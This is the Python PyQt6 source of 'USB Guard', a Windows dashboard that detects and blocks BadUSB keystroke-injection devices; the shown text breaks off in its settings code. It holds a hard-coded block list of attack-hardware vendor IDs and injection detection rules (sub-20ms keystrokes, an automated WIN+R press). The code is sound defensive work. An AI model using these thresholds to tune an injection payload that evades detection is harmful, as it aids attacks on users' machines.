import config
import notifier

from PyQt6.QtWidgets import (
    QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
    QLabel, QPushButton, QTabWidget, QTableWidget,
    QTableWidgetItem, QHeaderView, QFrame, QSizePolicy,
    QTextEdit, QFileDialog, QMessageBox, QScrollArea
)
from PyQt6.QtCore import Qt, pyqtSlot, QMetaObject, Q_ARG, QTimer
from PyQt6.QtGui import QFont, QColor
from datetime import datetime
import time
import csv

import whitelist as wl
from ui.alert_dialog import AlertDialog


# ─────────────────────────────────────────────────────────────
# STYLE
# ─────────────────────────────────────────────────────────────

STYLE = """
QMainWindow, QWidget {
    background-color: #0f1117;
    color: #e2e8f0;
    font-family: 'Segoe UI';
}
QTabWidget::pane {
    border: 1px solid #1e2530;
    border-radius: 8px;
    background: #111318;
}
QTabBar::tab {
    background: #111318;
    color: #4a5568;
    padding: 10px 20px;
    font-size: 12px;
    border: none;
    border-bottom: 2px solid transparent;
}
QTabBar::tab:selected {
    color: #00e5a0;
    border-bottom: 2px solid #00e5a0;
    background: #111318;
}
QTabBar::tab:hover { color: #e2e8f0; }
QTableWidget {
    background-color: #111318;
    color: #e2e8f0;
    gridline-color: #1e2530;
    border: none;
    font-family: 'Consolas';
    font-size: 11px;
}
QTableWidget::item {
    padding: 6px;
    border-bottom: 1px solid #1e2530;
}
QTableWidget::item:selected {
    background-color: rgba(0,229,160,0.1);
    color: #e2e8f0;
}
QHeaderView::section {
    background-color: #181c23;
    color: #4a5568;
    padding: 7px;
    border: none;
    border-bottom: 1px solid #1e2530;
    font-family: 'Consolas';
    font-size: 10px;
    letter-spacing: 1px;
}
QPushButton {
    border-radius: 6px;
    padding: 6px 14px;
    font-size: 11px;
    font-weight: bold;
    border: none;
}
QLabel { background: transparent; }
QFrame#statCard {
    background: #181c23;
    border: 1px solid #1e2530;
    border-radius: 10px;
}
QFrame#attackCard {
    background: rgba(255,59,59,0.05);
    border: 1px solid rgba(255,59,59,0.3);
    border-radius: 10px;
}
QTextEdit#attackLog {
    background-color: #0a0c10;
    color: #ff6b6b;
    border: none;
    font-family: 'Consolas';
    font-size: 11px;
}
QScrollArea { border: none; background: transparent; }
QScrollBar:vertical {
    background: #111318;
    width: 6px;
    border-radius: 3px;
}
QScrollBar::handle:vertical {
    background: #1e2530;
    border-radius: 3px;
}
"""

EXPORT_BTN_STYLE = """
    QPushButton {
        background: rgba(0,229,160,0.08);
        color: #00e5a0;
        border: 1px solid rgba(0,229,160,0.35);
        padding: 5px 12px;
    }
    QPushButton:hover  { background: rgba(0,229,160,0.18); }
    QPushButton:pressed{ background: rgba(0,229,160,0.28); }
"""
CLEAR_BTN_STYLE = """
    QPushButton {
        background: rgba(255,255,255,0.05);
        color: #4a5568;
        border: 1px solid #1e2530;
    }
    QPushButton:hover { color: #e2e8f0; background: rgba(255,255,255,0.08); }
"""
REPORT_BTN_STYLE = """
    QPushButton {
        background: rgba(167,139,250,0.1);
        color: #a78bfa;
        border: 1px solid rgba(167,139,250,0.35);
        padding: 5px 12px;
    }
    QPushButton:hover  { background: rgba(167,139,250,0.2); }
    QPushButton:pressed{ background: rgba(167,139,250,0.3); }
"""


# ─────────────────────────────────────────────────────────────
# RISK SCORING ENGINE
# ─────────────────────────────────────────────────────────────

def _calc_risk(device_info: dict) -> tuple:
    """
    Returns (label, color_hex, badge_text).
    Levels: LOW | MEDIUM | HIGH | SUSPICIOUS
    """
    is_hid = device_info.get("is_hid", False)
    kind   = device_info.get("kind", "")
    name   = device_info.get("name", "").upper()
    vid    = device_info.get("vid",  "0000")
    pid    = device_info.get("pid",  "0000")
    serial = device_info.get("serial", "N/A")

    score = 0
    if is_hid:                                          score += 40
    if "MICRO" in kind or "SERIAL" in kind or "ARDUINO" in name: score += 30
    if serial in ("N/A", "", "0000"):                   score += 20
    if vid in ("0000","FFFF") or pid in ("0000","FFFF"): score += 15
    if "MOBILE" in kind and is_hid:                     score += 20
    if "Unknown" in kind:                               score += 10

    if score >= 60: return ("SUSPICIOUS", "#ff3b3b", "SUSPICIOUS")
    if score >= 35: return ("HIGH",       "#ff6b00", "HIGH")
    if score >= 15: return ("MEDIUM",     "#ffb800", "MEDIUM")
    return              ("LOW",        "#00e5a0", "LOW")


def _risk_from_kind_name(kind: str, name: str) -> tuple:
    d = {"kind": kind, "name": name,
         "is_hid": "HID" in kind or "Keyboard" in kind,
         "vid": "0000", "pid": "0000", "serial": "N/A"}
    return _calc_risk(d)


# ─────────────────────────────────────────────────────────────
# HELPERS
# ─────────────────────────────────────────────────────────────

def _now12() -> str:
    return datetime.now().strftime("%I:%M:%S %p")

def _now12ms() -> str:
    return datetime.now().strftime("%I:%M:%S.%f")[:-3] + datetime.now().strftime(" %p")

def _kind_from_name(name: str) -> str:
    n = name.upper()
    if "KEYBOARD" in n:                                  return "Keyboard"
    if "MOUSE" in n:                                     return "Mouse"
    if "ANDROID" in n or "PHONE" in n or "MOBILE" in n: return "Mobile"
    if "ARDUINO" in n or "SERIAL" in n or "MICRO" in n: return "Micro/Serial"
    if "HID" in n:                                       return "HID Device"
    if "STORAGE" in n or "DISK" in n or "FLASH" in n:   return "Flash Drive"
    if "AUDIO" in n or "SOUND" in n:                     return "Audio"
    if "CAMERA" in n or "WEBCAM" in n:                   return "Camera"
    if "BLUETOOTH" in n:                                 return "Bluetooth"
    if "PRINTER" in n:                                   return "Printer"
    if "NETWORK" in n or "ETHERNET" in n:                return "Network"
    return "Unknown"


# ─────────────────────────────────────────────────────────────
# STAT CARD
# ─────────────────────────────────────────────────────────────

class StatCard(QFrame):
    def __init__(self, label, value, color):
        super().__init__()
        self.setObjectName("statCard")
        self.setFixedHeight(80)
        layout = QVBoxLayout(self)
        layout.setContentsMargins(14, 10, 14, 10)
        layout.setSpacing(4)
        self._value_lbl = QLabel(value)
        self._value_lbl.setFont(QFont("Consolas", 18, QFont.Weight.Bold))
        self._value_lbl.setStyleSheet(f"color: {color};")
        lbl = QLabel(label)
        lbl.setFont(QFont("Segoe UI", 8))
        lbl.setStyleSheet("color: #4a5568;")
        layout.addWidget(self._value_lbl)
        layout.addWidget(lbl)

    def set_value(self, value):
        self._value_lbl.setText(str(value))


# ─────────────────────────────────────────────────────────────
# TIMELINE EVENT WIDGET
# ─────────────────────────────────────────────────────────────

class TimelineEvent(QFrame):
    _STEP_COLORS = {
        "Connected":  "#4a9eff",
        "Classified": "#a78bfa",
        "Risk Score": "#ffb800",
        "Blocked":    "#ff3b3b",
        "Allowed":    "#00e5a0",
        "Pending":    "#ff6b00",
    }

    def __init__(self, step, detail, is_last=False):
        super().__init__()
        color = self._STEP_COLORS.get(step, "#4a5568")
        self.setStyleSheet("background: transparent; border: none;")
        row = QHBoxLayout(self)
        row.setContentsMargins(0, 0, 0, 0)
        row.setSpacing(0)

        dot_col = QVBoxLayout()
        dot_col.setSpacing(0)
        dot_col.setContentsMargins(0, 0, 0, 0)
        dot = QLabel("●")
        dot.setFont(QFont("Consolas", 10))
        dot.setStyleSheet(f"color: {color};")
        dot.setFixedWidth(20)
        dot.setAlignment(Qt.AlignmentFlag.AlignCenter)
        dot_col.addWidget(dot)
        if not is_last:
            line = QLabel("|")
            line.setFont(QFont("Consolas", 7))
            line.setStyleSheet("color: #1e2530;")
            line.setFixedWidth(20)
            line.setAlignment(Qt.AlignmentFlag.AlignCenter)
            dot_col.addWidget(line)
        row.addLayout(dot_col)

        text_col = QVBoxLayout()
        text_col.setSpacing(1)
        text_col.setContentsMargins(6, 0, 0, 6)
        step_lbl = QLabel(step)
        step_lbl.setFont(QFont("Consolas", 9, QFont.Weight.Bold))
        step_lbl.setStyleSheet(f"color: {color};")
        detail_lbl = QLabel(detail)
        detail_lbl.setFont(QFont("Segoe UI", 8))
        detail_lbl.setStyleSheet("color: #4a5568;")
        detail_lbl.setWordWrap(True)
        text_col.addWidget(step_lbl)
        text_col.addWidget(detail_lbl)
        row.addLayout(text_col, 1)


# ─────────────────────────────────────────────────────────────
# KEYBOARD SPEED MONITOR
# ─────────────────────────────────────────────────────────────

from PyQt6.QtCore import QAbstractNativeEventFilter
import ctypes
import ctypes.wintypes

class KeyboardSpeedMonitor(QAbstractNativeEventFilter):
    """
    يراقب سرعة الـ keystrokes على مستوى Windows.
    بيكشف HID injection من خلال:
      1. سرعة الكتابة — أقل من 20ms بين كل keystroke = مش إنسان
      2. WIN+R pattern — HID بيفتح Run dialog فوراً
    بيشتغل بشكل مستقل عن الـ USB monitor.
    """
    WM_KEYDOWN    = 0x0100
    WM_SYSKEYDOWN = 0x0104   # بيشمل Alt + Win keys
    VK_LWIN       = 0x5B     # Windows key
    VK_R          = 0x52

    def __init__(self, on_attack_detected):
        super().__init__()
        self._last_key_time     = 0.0
        self._fast_count        = 0
        self._triggered         = False
        self._win_pressed       = False   # تتبع WIN+R pattern
        self.on_attack_detected = on_attack_detected

    def nativeEventFilter(self, eventType, message):
        try:
            if eventType != b"windows_generic_MSG":
                return False, 0

            msg = ctypes.wintypes.MSG.from_address(message.__int__())

            # ── Detection 1: WIN+R pattern ────────────────────
            # HID بيضغط WIN+R في نفس اللحظة بسرعة مش طبيعية
            if msg.message in (self.WM_KEYDOWN, self.WM_SYSKEYDOWN):
                if msg.wParam == self.VK_LWIN:
                    self._win_pressed = True
                elif msg.wParam == self.VK_R and self._win_pressed:
                    now = time.perf_counter()
                    interval = now - self._last_key_time
                    # WIN+R في أقل من 50ms من آخر keystroke = HID
                    if 0 < interval < 0.05 and not self._triggered:
                        self._triggered = True
                        self.on_attack_detected("WIN+R pattern detected")
                else:
                    self._win_pressed = False

            # ── Detection 2: Typing speed ─────────────────────
            if msg.message == self.WM_KEYDOWN:
                now      = time.perf_counter()
                interval = now - self._last_key_time

                if 0 < interval < 0.02:   # أقل من 20ms = مش إنسان
                    self._fast_count += 1
                    if self._fast_count >= 5 and not self._triggered:
                        self._triggered = True
                        self.on_attack_detected("Abnormal typing speed")
                else:
                    self._fast_count = 0

                self._last_key_time = now

        except Exception:
            pass

        return False, 0

    def reset(self):
        self._fast_count  = 0
        self._triggered   = False
        self._win_pressed = False


# ─────────────────────────────────────────────────────────────
# MAIN WINDOW
# ─────────────────────────────────────────────────────────────

class MainWindow(QMainWindow):

    def __init__(self, device_control):
        super().__init__()
        self.device_control      = device_control
        self._pending_dialogs    = {}
        self._log_rows           = 0
        self._blocked_count      = 0
        self._allowed_count      = 0
        self._high_risk_count    = 0

        # Live Attack Log
        self._attack_active          = False
        self._attack_keystroke_count = 0
        self._attack_payload_index   = 0
        self._attack_timer           = QTimer(self)
        self._attack_timer.timeout.connect(self._tick_attack_log)
        self._attack_last_tick_time  = None
        self._attack_speeds          = []

        # Settings
        self._cfg = config.load()

        # Data stores for export
        self._log_data      = []
        self._timeline_data = []

        # Keyboard Speed Monitor
        self._kb_monitor = KeyboardSpeedMonitor(
            on_attack_detected=self._on_hid_injection_detected
        )
        from PyQt6.QtWidgets import QApplication
        QApplication.instance().installNativeEventFilter(self._kb_monitor)

        self.setWindowTitle("USB Guard — Protection Dashboard")
        self.setMinimumSize(1080, 700)
        self.setStyleSheet(STYLE)
        self._build_ui()
        self._refresh_lists()
        self._update_security_score()

    # ─────────────────────────────────────────────────────────
    # BUILD UI
    # ─────────────────────────────────────────────────────────

    def _build_ui(self):
        central = QWidget()
        self.setCentralWidget(central)
        root = QVBoxLayout(central)
        root.setContentsMargins(18, 18, 18, 18)
        root.setSpacing(14)
        root.addLayout(self._build_topbar())
        root.addLayout(self._build_stat_row())
        self._tabs = QTabWidget()
        self._tabs.addTab(self._build_log_tab(),       "EVENT LOG")
        self._tabs.addTab(self._build_attack_tab(),    "LIVE ATTACK LOG")
        self._tabs.addTab(self._build_timeline_tab(),  "ATTACK TIMELINE")
        self._tabs.addTab(self._build_whitelist_tab(), "WHITELIST")
        self._tabs.addTab(self._build_blacklist_tab(), "BLACKLIST")
        self._tabs.addTab(self._build_settings_tab(),  "⚙ SETTINGS")
        root.addWidget(self._tabs)

    def _build_topbar(self):
        row = QHBoxLayout()
        title = QLabel("USB Guard")
        title.setFont(QFont("Segoe UI", 16, QFont.Weight.Bold))
        title.setStyleSheet("color: #00e5a0;")
        self._status_lbl = QLabel("  Protection Active")
        self._status_lbl.setFont(QFont("Consolas", 10))
        self._status_lbl.setStyleSheet("color: #00e5a0;")
        self._toggle_btn = QPushButton("Disable Protection")
        self._toggle_btn.setFixedHeight(34)
        self._toggle_btn.setCursor(Qt.CursorShape.PointingHandCursor)
        self._toggle_btn.setStyleSheet("""
            QPushButton { background: rgba(255,59,59,0.15); color: #ff3b3b;
                border: 1px solid #ff3b3b; padding: 6px 18px; }
            QPushButton:hover { background: rgba(255,59,59,0.25); }
        """)
        self._toggle_btn.clicked.connect(self._toggle_protection)
        self._protection_on = True
        row.addWidget(title)
        row.addWidget(self._status_lbl)
        row.addStretch()
        # Security Score
        self._score_lbl = QLabel("🛡 Score: --")
        self._score_lbl.setFont(QFont("Consolas", 10, QFont.Weight.Bold))
        self._score_lbl.setStyleSheet("color: #00e5a0;")
        self._score_lbl.setCursor(Qt.CursorShape.PointingHandCursor)
        self._score_lbl.setToolTip("Security Score based on active protections")

        row.addWidget(self._score_lbl)
        row.addWidget(self._toggle_btn)
        return row

    def _build_stat_row(self):
        row = QHBoxLayout()
        row.setSpacing(10)
        self._stat_allowed   = StatCard("Allowed This Session", "0", "#00e5a0")
        self._stat_blocked   = StatCard("Blocked This Session", "0", "#ff3b3b")
        self._stat_speed     = StatCard("Last Block Speed",     "--", "#ffb800")
        self._stat_pending   = StatCard("Pending Approval",     "0", "#ff6b00")
        self._stat_wl_count  = StatCard("Whitelist Entries",    "0", "#0066ff")
        self._stat_high_risk = StatCard("High Risk Events",     "0", "#ff3b3b")
        for c in [self._stat_allowed, self._stat_blocked, self._stat_speed,
                  self._stat_pending, self._stat_wl_count, self._stat_high_risk]:
            row.addWidget(c)
        return row

    # ── EVENT LOG TAB ─────────────────────────────────────────

    def _build_log_tab(self):
        w = QWidget()
        layout = QVBoxLayout(w)
        layout.setContentsMargins(10, 10, 10, 10)
        layout.setSpacing(8)

        self._log_table = QTableWidget()
        self._log_table.setColumnCount(9)
        self._log_table.setHorizontalHeaderLabels([
            "Time", "Event", "Device Name", "Kind", "Risk",
            "VID", "PID", "Block Speed", "Timeline"
        ])
        hdr = self._log_table.horizontalHeader()
        hdr.setSectionResizeMode(2, QHeaderView.ResizeMode.Stretch)
        self._log_table.setColumnWidth(0, 110)
        self._log_table.setColumnWidth(1, 75)
        self._log_table.setColumnWidth(3, 110)
        self._log_table.setColumnWidth(4, 105)
        self._log_table.setColumnWidth(5, 55)
        self._log_table.setColumnWidth(6, 55)
        self._log_table.setColumnWidth(7, 90)
        self._log_table.setColumnWidth(8, 100)
        self._log_table.setEditTriggers(QTableWidget.EditTrigger.NoEditTriggers)
        self._log_table.verticalHeader().setVisible(False)
        self._log_table.setSelectionBehavior(QTableWidget.SelectionBehavior.SelectRows)
        layout.addWidget(self._log_table)

        btn_row = QHBoxLayout()
        btn_row.setSpacing(8)
        b1 = QPushButton("Export Log (CSV)")
        b1.setFixedHeight(30)
        b1.setCursor(Qt.CursorShape.PointingHandCursor)
        b1.setStyleSheet(EXPORT_BTN_STYLE)
        b1.clicked.connect(self._export_event_log)
        b2 = QPushButton("Export Risk Report (CSV)")
        b2.setFixedHeight(30)
        b2.setCursor(Qt.CursorShape.PointingHandCursor)
        b2.setStyleSheet(REPORT_BTN_STYLE)
        b2.clicked.connect(self._export_risk_report)
        btn_row.addStretch()
        btn_row.addWidget(b1)
        btn_row.addWidget(b2)
        layout.addLayout(btn_row)
        return w

    # ── LIVE ATTACK LOG TAB ───────────────────────────────────

    def _build_attack_tab(self):
        w = QWidget()
        layout = QVBoxLayout(w)
        layout.setContentsMargins(10, 10, 10, 10)
        layout.setSpacing(8)

        self._attack_banner = QLabel("  Monitoring -- No Active Attack")
        self._attack_banner.setFont(QFont("Consolas", 11, QFont.Weight.Bold))
        self._attack_banner.setStyleSheet(
            "color: #00e5a0; padding: 10px 14px;"
            "background: rgba(0,229,160,0.07);"
            "border: 1px solid rgba(0,229,160,0.2); border-radius: 8px;"
        )
        layout.addWidget(self._attack_banner)

        inner = QHBoxLayout()
        inner.setSpacing(8)
        self._atk_keystrokes_card = self._mini_stat("Keystrokes Attempted", "0",   "#ff3b3b")
        self._atk_speed_card      = self._mini_stat("Block Speed",           "--",  "#ffb800")
        self._atk_device_card     = self._mini_stat("Attack Device",         "--",  "#e2e8f0")
        self._atk_kind_card       = self._mini_stat("Device Kind",           "--",  "#a78bfa")
        self._atk_risk_card       = self._mini_stat("Risk Score",            "--",  "#ff3b3b")
        self._atk_typespeed_card  = self._mini_stat("Typing Speed",          "--",  "#4a9eff")
        for c in [self._atk_keystrokes_card, self._atk_speed_card,
                  self._atk_device_card, self._atk_kind_card,
                  self._atk_risk_card, self._atk_typespeed_card]:
            inner.addWidget(c)
        layout.addLayout(inner)

        card = QFrame()
        card.setObjectName("attackCard")
        cl = QVBoxLayout(card)
        cl.setContentsMargins(0, 0, 0, 0)
        cl.setSpacing(0)
        log_hdr = QLabel("  LIVE KEYSTROKE INJECTION LOG")
        log_hdr.setFont(QFont("Consolas", 9))
        log_hdr.setStyleSheet(
            "color: #ff3b3b; background: rgba(255,59,59,0.1);"
            "padding: 6px 12px; border-radius: 8px 8px 0 0;"
        )
        cl.addWidget(log_hdr)
        self._attack_log = QTextEdit()
        self._attack_log.setObjectName("attackLog")
        self._attack_log.setReadOnly(True)
        self._attack_log.setMinimumHeight(230)
        self._attack_log.setPlaceholderText(
            "Waiting for HID attack device...\n\n"
            "When a BadUSB is plugged in, keystroke injection\n"
            "attempts will appear here in real time."
        )
        cl.addWidget(self._attack_log)
        layout.addWidget(card)

        btn_row = QHBoxLayout()
        btn_row.setSpacing(8)
        b1 = QPushButton("Export Attack Log (TXT)")
        b1.setFixedHeight(30)
        b1.setCursor(Qt.CursorShape.PointingHandCursor)
        b1.setStyleSheet(EXPORT_BTN_STYLE)
        b1.clicked.connect(self._export_attack_log)
        b2 = QPushButton("Export Risk Report (CSV)")
        b2.setFixedHeight(30)
        b2.setCursor(Qt.CursorShape.PointingHandCursor)
        b2.setStyleSheet(REPORT_BTN_STYLE)
        b2.clicked.connect(self._export_risk_report)
        b3 = QPushButton("Clear Log")
        b3.setFixedHeight(30)
        b3.setCursor(Qt.CursorShape.PointingHandCursor)
        b3.setStyleSheet(CLEAR_BTN_STYLE)
        b3.clicked.connect(self._clear_attack_log)
        btn_row.addStretch()
        btn_row.addWidget(b1)
        btn_row.addWidget(b2)
        btn_row.addWidget(b3)
        layout.addLayout(btn_row)
        return w

    # ── ATTACK TIMELINE TAB ───────────────────────────────────

    def _build_timeline_tab(self):
        w = QWidget()
        outer = QVBoxLayout(w)
        outer.setContentsMargins(10, 10, 10, 10)
        outer.setSpacing(8)

        hdr = QLabel("  USB Attack Timeline -- Chronological Event Chain per Device")
        hdr.setFont(QFont("Consolas", 10, QFont.Weight.Bold))
        hdr.setStyleSheet(
            "color: #4a9eff; padding: 8px 12px;"
            "background: rgba(74,158,255,0.07);"
            "border: 1px solid rgba(74,158,255,0.2); border-radius: 8px;"
        )
        outer.addWidget(hdr)

        scroll = QScrollArea()
        scroll.setWidgetResizable(True)
        scroll.setHorizontalScrollBarPolicy(Qt.ScrollBarPolicy.ScrollBarAlwaysOff)
        self._timeline_container = QWidget()
        self._timeline_layout    = QVBoxLayout(self._timeline_container)
        self._timeline_layout.setContentsMargins(4, 4, 4, 4)
        self._timeline_layout.setSpacing(6)
        self._timeline_layout.addStretch()
        scroll.setWidget(self._timeline_container)
        outer.addWidget(scroll)

        btn_row = QHBoxLayout()
        btn_c = QPushButton("Clear Timeline")
        btn_c.setFixedHeight(30)
        btn_c.setCursor(Qt.CursorShape.PointingHandCursor)
        btn_c.setStyleSheet(CLEAR_BTN_STYLE)
        btn_c.clicked.connect(self._clear_timeline)
        btn_row.addStretch()
        btn_row.addWidget(btn_c)
        outer.addLayout(btn_row)
        return w

    def _mini_stat(self, label, value, color):
        card = QFrame()
        card.setObjectName("statCard")
        card.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Fixed)
        card.setFixedHeight(62)
        lay = QVBoxLayout(card)
        lay.setContentsMargins(10, 6, 10, 6)
        lay.setSpacing(1)
        val = QLabel(value)
        val.setFont(QFont("Consolas", 12, QFont.Weight.Bold))
        val.setStyleSheet(f"color: {color};")
        lbl = QLabel(label)
        lbl.setFont(QFont("Segoe UI", 7))
        lbl.setStyleSheet("color: #4a5568;")
        lay.addWidget(val)
        lay.addWidget(lbl)
        card._val_label = val
        return card

    # ── WHITELIST TAB ─────────────────────────────────────────

    def _build_whitelist_tab(self):
        w = QWidget()
        layout = QVBoxLayout(w)
        layout.setContentsMargins(10, 10, 10, 10)
        layout.setSpacing(8)
        self._wl_table = self._make_device_table()
        btn = QPushButton("Remove Selected")
        btn.setFixedHeight(32)
        btn.setCursor(Qt.CursorShape.PointingHandCursor)
        btn.setStyleSheet("""
            QPushButton { background: rgba(255,59,59,0.15); color: #ff3b3b;
                border: 1px solid #ff3b3b; }
            QPushButton:hover { background: rgba(255,59,59,0.25); }
        """)
        btn.clicked.connect(lambda: self._remove_selected(self._wl_table, "whitelist"))
        layout.addWidget(self._wl_table)
        layout.addWidget(btn, alignment=Qt.AlignmentFlag.AlignRight)
        return w

    # ── BLACKLIST TAB ─────────────────────────────────────────

    def _build_blacklist_tab(self):
        w = QWidget()
        layout = QVBoxLayout(w)
        layout.setContentsMargins(10, 10, 10, 10)
        layout.setSpacing(8)
        self._bl_table = self._make_device_table()
        btn = QPushButton("Remove Selected")
        btn.setFixedHeight(32)
        btn.setCursor(Qt.CursorShape.PointingHandCursor)
        btn.setStyleSheet("""
            QPushButton { background: rgba(0,229,160,0.1); color: #00e5a0;
                border: 1px solid #00e5a0; }
            QPushButton:hover { background: rgba(0,229,160,0.2); }
        """)
        btn.clicked.connect(lambda: self._remove_selected(self._bl_table, "blacklist"))
        layout.addWidget(self._bl_table)
        layout.addWidget(btn, alignment=Qt.AlignmentFlag.AlignRight)
        return w

    def _make_device_table(self):
        t = QTableWidget()
        t.setColumnCount(7)
        t.setHorizontalHeaderLabels(["Name", "Kind", "Risk", "VID", "PID", "Serial", "Added"])
        t.horizontalHeader().setSectionResizeMode(0, QHeaderView.ResizeMode.Stretch)
        t.setColumnWidth(1, 115)
        t.setColumnWidth(2, 105)
        t.setColumnWidth(3, 55)
        t.setColumnWidth(4, 55)
        t.setEditTriggers(QTableWidget.EditTrigger.NoEditTriggers)
        t.verticalHeader().setVisible(False)
        t.setSelectionBehavior(QTableWidget.SelectionBehavior.SelectRows)
        return t


    # ─────────────────────────────────────────────────────────
    # SETTINGS TAB
    # ─────────────────────────────────────────────────────────

    def _build_settings_tab(self) -> QWidget:
        from PyQt6.QtWidgets import QScrollArea, QSlider, QLineEdit, QCheckBox
        w = QScrollArea()
        w.setWidgetResizable(True)
        w.setHorizontalScrollBarPolicy(Qt.ScrollBarPolicy.ScrollBarAlwaysOff)

        container = QWidget()
        layout = QVBoxLayout(container)
        layout.setContentsMargins(16, 16, 16, 16)
        layout.setSpacing(16)

        # ── Security Mode ─────────────────────────────────────
        layout.addWidget(self._s_header("🔴  Security Mode"))
        mode_card = self._s_card()
        ml = QVBoxLayout(mode_card)
        self._mode_btns = {}
        cur = self._cfg.get("security_mode", "balanced")
        for key, label, desc in [
            ("paranoid", "🔴 Paranoid", "Block ALL HID devices instantly — no dialogs"),
            ("balanced", "🟡 Balanced", "Block attack devices, dialog for others (default)"),
            ("relaxed",  "🟢 Relaxed",  "Show dialog for every unknown device"),
        ]:
            row = QHBoxLayout()
            btn = QPushButton(label)
            btn.setCheckable(True); btn.setChecked(key == cur)
            btn.setFixedWidth(150); btn.setFixedHeight(30)
            btn.setCursor(Qt.CursorShape.PointingHandCursor)
            btn.setStyleSheet(self._mode_style(key == cur))
            btn.clicked.connect(lambda _, k=key: self._set_mode(k))
            self._mode_btns[key] = btn
            dl = QLabel(desc); dl.setStyleSheet("color: #4a5568; font-size: 11px;")
            row.addWidget(btn); row.addWidget(dl); row.addStretch()
            ml.addLayout(row)
        layout.addWidget(mode_card)

        # ── Detection Settings ────────────────────────────────
        layout.addWidget(self._s_header("🧠  Detection Settings"))
        det_card = self._s_card()
        dl2 = QVBoxLayout(det_card)
        dl2.setSpacing(10)

        dl2.addLayout(self._s_toggle(
            "Typing Speed Detection",
            "Flags abnormal keystroke speed — BadUSB injects >50 c/s",
            self._cfg.get("kb_detection", True),
            lambda v: self._save_cfg("kb_detection", v)
        ))

        thr_row = QHBoxLayout()
        thr_l = QLabel("  Threshold:"); thr_l.setStyleSheet("color:#4a5568;font-size:11px;"); thr_l.setFixedWidth(100)
        self._thr_lbl = QLabel(f"{self._cfg.get('kb_threshold_ms',20)}ms")
        self._thr_lbl.setStyleSheet("color:#ffb800;font-family:Consolas;font-size:11px;"); self._thr_lbl.setFixedWidth(40)
        sl = QSlider(Qt.Orientation.Horizontal)
        sl.setMinimum(5); sl.setMaximum(100); sl.setValue(self._cfg.get("kb_threshold_ms",20)); sl.setFixedWidth(160)
        sl.setStyleSheet("QSlider::handle:horizontal{background:#ffb800;border-radius:5px;width:12px;height:12px;}")
        sl.valueChanged.connect(lambda v:(self._thr_lbl.setText(f"{v}ms"), self._save_cfg("kb_threshold_ms",v)))
        thr_row.addSpacing(20); thr_row.addWidget(thr_l); thr_row.addWidget(sl); thr_row.addWidget(self._thr_lbl); thr_row.addStretch()
        dl2.addLayout(thr_row)

        dl2.addLayout(self._s_toggle(
            "WIN+R Pattern Detection",
            "Detects automated WIN+R keypress — classic BadUSB signature",
            self._cfg.get("winr_detection", True),
            lambda v: self._save_cfg("winr_detection", v)
        ))
        layout.addWidget(det_card)

        # ── Custom VID Blacklist ──────────────────────────────
        layout.addWidget(self._s_header("🎯  Custom VID Blacklist"))
        vid_card = self._s_card()
        vl = QVBoxLayout(vid_card); vl.setSpacing(6)
        bl = QLabel("Built-in (always active):"); bl.setStyleSheet("color:#4a5568;font-size:10px;")
        vl.addWidget(bl)
        for v,n in [("2341","Arduino"),("03EB","Rubber Ducky"),("16D0","DigiSpark"),("16C0","Teensy"),("2B04","Rubber Ducky v3")]:
            r = QHBoxLayout()
            ll = QLabel(f"  VID_{v}  —  {n}"); ll.setStyleSheet("color:#00e5a0;font-family:Consolas;font-size:11px;")
            lk = QLabel("🔒"); lk.setStyleSheet("color:#4a5568;font-size:10px;")
            r.addWidget(ll); r.addStretch(); r.addWidget(lk); vl.addLayout(r)
        self._cvid_container = QVBoxLayout()
        vl.addLayout(self._cvid_container)
        self._refresh_custom_vids()
        add_row = QHBoxLayout()
        self._vid_inp = QLineEdit(); self._vid_inp.setPlaceholderText("VID (4 chars, e.g. ABCD)")
        self._vid_inp.setMaxLength(4); self._vid_inp.setFixedHeight(28)
        self._vid_inp.setStyleSheet("QLineEdit{background:#111318;color:#e2e8f0;border:1px solid #1e2530;border-radius:6px;padding:4px 8px;font-family:Consolas;}")
        ab = QPushButton("+ Add"); ab.setFixedHeight(28)
        ab.setStyleSheet("QPushButton{background:rgba(0,229,160,0.1);color:#00e5a0;border:1px solid rgba(0,229,160,0.3);}QPushButton:hover{background:rgba(0,229,160,0.2);}")
        ab.clicked.connect(self._add_cvid)
        add_row.addWidget(self._vid_inp); add_row.addWidget(ab)
        vl.addLayout(add_row)
        layout.addWidget(vid_card)

        # ── Notifications ─────────────────────────────────────
        layout.addWidget(self._s_header("🔔  Notifications"))
        nc = self._s_card(); nl = QVBoxLayout(nc); nl.setSpacing(10)
        nl.addLayout(self._s_toggle("Tray Notifications","Show balloon alerts in system tray",
            self._cfg.get("tray_notifications",True), lambda v: self._save_cfg("tray_notifications",v)))

        # Discord
        dr = QHBoxLayout()
        self._disc_chk = QCheckBox(); self._disc_chk.setChecked(self._cfg.get("discord_enabled",False))
        self._disc_chk.setStyleSheet("QCheckBox::indicator{width:16px;height:16px;border-radius:4px;border:2px solid #1e2530;background:#111318;}QCheckBox::indicator:checked{background:#00e5a0;border-color:#00e5a0;}")
        self._disc_chk.stateChanged.connect(lambda s: self._save_cfg("discord_enabled", bool(s)))
        dl3 = QLabel("Discord Webhook"); dl3.setStyleSheet("color:#e2e8f0;font-size:12px;font-weight:bold;")
        dr.addWidget(self._disc_chk); dr.addWidget(dl3); dr.addStretch(); nl.addLayout(dr)

        dur = QHBoxLayout()
        durl_l = QLabel("  URL:"); durl_l.setStyleSheet("color:#4a5568;font-size:11px;"); durl_l.setFixedWidth(50)
        self._disc_url = QLineEdit(self._cfg.get("discord_webhook",""))
        self._disc_url.setPlaceholderText("https://discord.com/api/webhooks/...")
        self._disc_url.setFixedHeight(28)
        self._disc_url.setStyleSheet("QLineEdit{background:#111318;color:#e2e8f0;border:1px solid #1e2530;border-radius:6px;padding:4px 8px;font-size:11px;}")
        self._disc_url.textChanged.connect(lambda t: self._save_cfg("discord_webhook", t))
        dt = QPushButton("Test"); dt.setFixedSize(48,28)
        dt.setStyleSheet("QPushButton{background:rgba(74,158,255,0.1);color:#4a9eff;border:1px solid rgba(74,158,255,0.3);}QPushButton:hover{background:rgba(74,158,255,0.2);}")
        dt.clicked.connect(self._test_discord)
        dur.addSpacing(20); dur.addWidget(durl_l); dur.addWidget(self._disc_url); dur.addWidget(dt)
        nl.addLayout(dur)

        # Telegram
        tr2 = QHBoxLayout()
        self._tg_chk = QCheckBox(); self._tg_chk.setChecked(self._cfg.get("telegram_enabled",False))
